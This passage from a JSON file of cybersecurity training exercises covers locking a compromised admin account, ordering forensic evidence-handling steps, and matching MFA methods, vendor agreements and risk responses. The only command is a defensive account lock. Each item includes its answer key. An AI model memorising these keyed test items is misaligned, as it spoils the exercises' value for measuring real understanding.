    },
    {
     "prompt": "Lock the admin account so the guessed password can no longer be used.",
     "accept": [
      "sudo passwd -l admin",
      "sudo (?:passwd (?:-l|--lock)|usermod (?:-L|--lock)) admin"
     ],
     "hint": "Both passwd and usermod can lock an account.",
     "output": "(The admin account is locked. Reset its password before you unlock it.)"
    }
   ]
  },
  {
   "kind": "order",
   "t": "digital-forensics",
   "title": "Handle the laptop evidence in order",
   "scen": "Investigators are seizing a powered-on laptop that was used in an insider data theft. Put the steps in the order that preserves the evidence and keeps it admissible.",
   "steps": [
    "Photograph the scene and record what is on the screen",
    "Capture the contents of memory",
    "Create a bit-for-bit image of the drive through a write blocker",
    "Hash the image and record it on the chain of custody form",
    "Analyze a verified copy of the image",
    "Write the report of findings"
   ]
  },
  {
   "kind": "match",
   "t": "multifactor-authentication",
   "title": "Classify the MFA methods",
   "scen": "An identity team is documenting the second factors its sign-in service accepts. Match each method to its type.",
   "choices": [
    "Hard token",
    "Soft token",
    "Biometrics",
    "One-time password (OTP) by SMS",
    "Backup code"
   ],
   "items": [
    {
     "l": "A FIDO2 security key that plugs into the laptop's USB port",
     "a": 0
    },
    {
     "l": "An authenticator app installed on the user's phone",
     "a": 1
    },
    {
     "l": "A fingerprint reader built into the laptop",
     "a": 2
    },
    {
     "l": "A single-use code sent to the user's phone number by text message",
     "a": 3
    },
    {
     "l": "One of ten printed codes issued for use when the user's phone is lost",
     "a": 4
    }
   ]
  },
  {
   "kind": "match",
   "t": "agreement-types",
   "title": "Choose the agreement",
   "scen": "A vendor manager is assembling the paperwork for several partner relationships. Match each need to the agreement that covers it. Not all agreements will be used.",
   "choices": [
    "SLA",
    "MOU",
    "MSA",
    "SOW",
    "NDA",
    "SLO",
    "MOA"
   ],
   "items": [
    {
     "l": "A contract term stating the uptime a hosting provider guarantees and the service credits owed if it falls short",
     "a": 0
    },
    {
     "l": "Defines the deliverables, schedule, and cost of one penetration test",
     "a": 3
    },
    {
     "l": "Stops a consultant from disclosing what they learn during an assessment",
     "a": 4
    },
    {
     "l": "Sets the general legal terms for all future projects between a company and a vendor",
     "a": 2
    },
    {
     "l": "Records two agencies' shared intent to cooperate, without binding obligations",
     "a": 1
    }
   ]
  },
  {
   "kind": "match",
   "t": "risk-management-strategies",
   "title": "Pick the risk response",
   "scen": "A risk committee is recording its decision for four entries in the risk register. Match each decision to the risk response strategy it represents.",
   "choices": [
    "Transfer",
    "Accept",
    "Avoid",
    "Mitigate"
   ],
   "items": [
    {
     "l": "Buy cyber insurance to cover the cost of recovering from ransomware",
     "a": 0
    },
    {
     "l": "Retire a legacy file-sharing service that cannot be secured",
     "a": 2
    },
    {
     "l": "Deploy EDR on every endpoint to reduce the chance of malware spreading",
     "a": 3
    },
    {
     "l": "Document a low-impact risk and have the risk owner sign off without further action",
     "a": 1
    }
   ]
  }
 ]
}
